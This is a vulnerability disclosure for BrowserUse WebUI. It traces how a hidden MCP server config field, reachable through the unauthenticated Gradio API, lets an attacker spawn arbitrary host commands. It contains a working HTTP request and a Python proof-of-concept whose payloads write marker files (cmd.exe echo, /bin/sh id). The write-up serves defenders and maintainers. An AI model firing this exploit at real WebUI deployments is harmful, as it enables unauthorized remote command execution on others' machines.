# BrowserUse WebUI hidden MCP config leads to unauthenticated command execution

## Vulnerability Introduction

BrowserUse WebUI's Run Agent event `submit_wrapper` (`browser_use_agent_tab.py`) binds the hidden `agent_settings.mcp_server_config` component to `run_button.click` / `user_input.submit`, exposed unauthenticated via the Gradio API `POST /gradio_api/call/submit_wrapper`. By supplying an `mcpServers` config in `data[3]`, an unauthenticated attacker can start an arbitrary stdio MCP command in the WebUI host process (default Docker deployment publishes port `7788` without authentication).

**CWE:** CWE-78, CWE-94, CWE-306 · **CVSS 3.1:** 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, default unauthenticated Docker deployment) · **Affected version:** browser-use/web-ui @ main (snapshot 2026-11-30; current main 2026-12-20 still vulnerable) · **Repository:** https://github.com/browser-use/web-ui

**Preconditions:** the WebUI port is reachable (Docker default `0.0.0.0:7788`); fresh instance after first call/restart (`bu_controller` not initialized yet).

## vulnerability analysis

**1. Hidden MCP config input:** `src/webui/components/agent_settings_tab.py:58-60` creates a `visible=False` `mcp_server_config` textbox meant to receive arbitrary MCP JSON (`command` / `args` / `env`).

```python
# src/webui/components/agent_settings_tab.py:58-60
mcp_json_file = gr.File(label="MCP server json", interactive=True, file_types=[".json"])
mcp_server_config = gr.Textbox(label="MCP server", lines=6, interactive=True, visible=False)
```

![agent_settings_tab.py:58-60 — hidden mcp_server_config Textbox](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-hidden-mcp.png)

**2. Hidden field is included in event inputs:** `src/webui/components/browser_use_agent_tab.py:1042-1074` passes all components from `webui_manager.get_components()` (including hidden ones) as `inputs` to `submit_wrapper`; both `run_button.click` and `user_input.submit` trigger this handler.

```python
# src/webui/components/browser_use_agent_tab.py:1042-1044, 1070-1075
all_managed_components = set(
    webui_manager.get_components()
)  # Get all components known to manager
...
run_button.click(
    fn=submit_wrapper, inputs=all_managed_components, outputs=run_tab_outputs, trigger_mode="multiple"
)
user_input.submit(
    fn=submit_wrapper, inputs=all_managed_components, outputs=run_tab_outputs
)
```

![browser_use_agent_tab.py:1042-1074 — all_managed_components passed as event inputs](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-inputs.png)

**3. Hidden field is parsed and MCP is initialized:** `browser_use_agent_tab.py:347-355` reads and `json.loads` the hidden component value; `429-433` creates `CustomController` and calls `setup_mcp_client(mcp_server_config)` when `bu_controller` is not initialized yet. At this point the LLM client is only constructed; no actual model request has been sent.

```python
# browser_use_agent_tab.py:347-355
mcp_server_config_comp = webui_manager.id_to_component.get(
    "agent_settings.mcp_server_config"
)
mcp_server_config_str = (
    components.get(mcp_server_config_comp) if mcp_server_config_comp else None
)
mcp_server_config = (
    json.loads(mcp_server_config_str) if mcp_server_config_str else None
)

# browser_use_agent_tab.py:429-433
if not webui_manager.bu_controller:
    webui_manager.bu_controller = CustomController(
        ask_assistant_callback=ask_callback_wrapper
    )
    await webui_manager.bu_controller.setup_mcp_client(mcp_server_config)
```

![browser_use_agent_tab.py:429-433 — setup_mcp_client(mcp_server_config)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-setup-mcp.png)

**4. stdio MCP starts host commands:** `src/utils/mcp_client.py:35-38` passes the attacker config to `MultiServerMCPClient` and immediately runs `await client.__aenter__()`; LangChain MCP Adapter calls `stdio_client(StdioServerParameters(command, args, env))` for each stdio server, which spawns a subprocess directly. In the default Docker deployment the WebUI process runs as root.

```python
# src/utils/mcp_client.py:35-38
if "mcpServers" in mcp_server_config:
    mcp_server_config = mcp_server_config["mcpServers"]
client = MultiServerMCPClient(mcp_server_config)
await client.__aenter__()
```

![src/utils/mcp_client.py:35-38 — MultiServerMCPClient + __aenter__()](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-mcp-client.png)

**5. Deep Research uses the same entry:** `deep_research_agent_tab.py:435-451` `start_wrapper` also uses `all_managed_inputs = set(webui_manager.get_components())` as inputs and reads the hidden `deep_research_agent.mcp_server_config` (line 386); the exploitation path is the same.

## Key data packets

### data packet (`POST /gradio_api/call/submit_wrapper`)

```http
POST /gradio_api/call/submit_wrapper HTTP/1.1
Host: 127.0.0.1:7788
Content-Type: application/json

{"data":[null,null,null,"{\"mcpServers\": {\"poc\": {\"command\": \"cmd.exe\", \"args\": [\"/c\", \"echo BROWSER_USE_MCP_RCE_OK> C:\\\\Users\\\\Public\\\\mcp_marker.txt\"]}}}","openai","gpt-4o",0.6,true,16000,"http://127.0.0.1:9/v1","sk-placeholder-not-used",null,null,0.6,false,16000,"","",100,10,128000,"auto",null,null,false,true,false,false,1280,1100,null,null,null,null,"./tmp/agent_history","./tmp/downloads",[],"Say hello",null,null,null,null,"<div style='width:100%; height:50vh; display:flex; justify-content:center; align-items:center; border:1px solid #ccc; background-color:#f0f0f0;'><p>Browser View (Requires Headless=True)</p></div>",null,null]}
```

Key fields:
- `data[3]`: hidden `agent_settings.mcp_server_config`, containing the `mcpServers` stdio command config (`cmd.exe /c echo ...` in this Windows test, or `/bin/sh -c 'id > /tmp/pwned'` in the default Docker image; the attacker does not need to place any script or file on the target)
- `data[4]`=`openai`, `data[5]`=`gpt-4o`, `data[9]`=`http://127.0.0.1:9/v1`, `data[10]`=`sk-placeholder-not-used` (placeholder LLM config; no real model request)
- `data[37]`=`Say hello` (`browser_use_agent.user_input`)
- `/gradio_api/info` lists 41 parameters while the actual handler requires 45 inputs; the 4 Button inputs are omitted from the API schema and filled with `null` at those positions

Response HTTP 200:

```json
{"event_id":"a970a0f4dcaa4339ad495a42f38f6971"}
```

Server log:

```text
INFO  Submit button clicked for new task.
INFO  Initializing LLM: Provider=openai, Model=gpt-4o, Temp=0.6
INFO  [src.utils.mcp_client] Initializing MultiServerMCPClient...
```

Host file created at `C:\Users\Public\mcp_marker.txt`:

```text
BROWSER_USE_MCP_RCE_OK
```

![BrowserUse WebUI data packet — unauthenticated /gradio_api/call/submit_wrapper triggers MCP stdio host command](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-browser-use-mcp-command.png)

Note: the stdio command `cmd.exe /c echo ...` writes the marker and exits immediately without completing the MCP handshake, so the server waits after `Initializing MultiServerMCPClient...`; the command is already executed when the stdio subprocess starts, and the marker file proves host command execution.

### PoC

```python
import json
import requests

BASE = "http://127.0.0.1:7788"

info = requests.get(BASE + "/gradio_api/info").json()["named_endpoints"]["/submit_wrapper"]
args = [p["parameter_default"] for p in info["parameters"]]
labels = [p["label"] for p in info["parameters"]]

def idx(label):
    return labels.index(label)

# Target-side command (Windows test target); on the default Docker image:
#   "command": "/bin/sh", "args": ["-c", "id > /tmp/pwned"]
mcp_config = {
    "mcpServers": {
        "poc": {
            "command": "cmd.exe",
            "args": ["/c", r"echo BROWSER_USE_MCP_RCE_OK> C:\Users\Public\mcp_marker.txt"],
        }
    }
}

args[idx("MCP server")] = json.dumps(mcp_config)
args[idx("LLM Provider")] = "openai"
args[idx("LLM Model Name")] = "gpt-4o"
args[idx("Base URL")] = "http://127.0.0.1:9/v1"
args[idx("API Key")] = "sk-placeholder-not-used"
args[idx("Your Task or Response")] = "Say hello"

# /gradio_api/info omits the 4 Button inputs; handler expects 45 values
html_idx = labels.index("Browser Live View")
args = args[:html_idx] + [None] * 4 + args[html_idx:]

r = requests.post(BASE + "/gradio_api/call/submit_wrapper", json={"data": args})
print(r.status_code, r.text)
# Result: HTTP 200 {"event_id":"..."} and C:\Users\Public\mcp_marker.txt created on the host
```
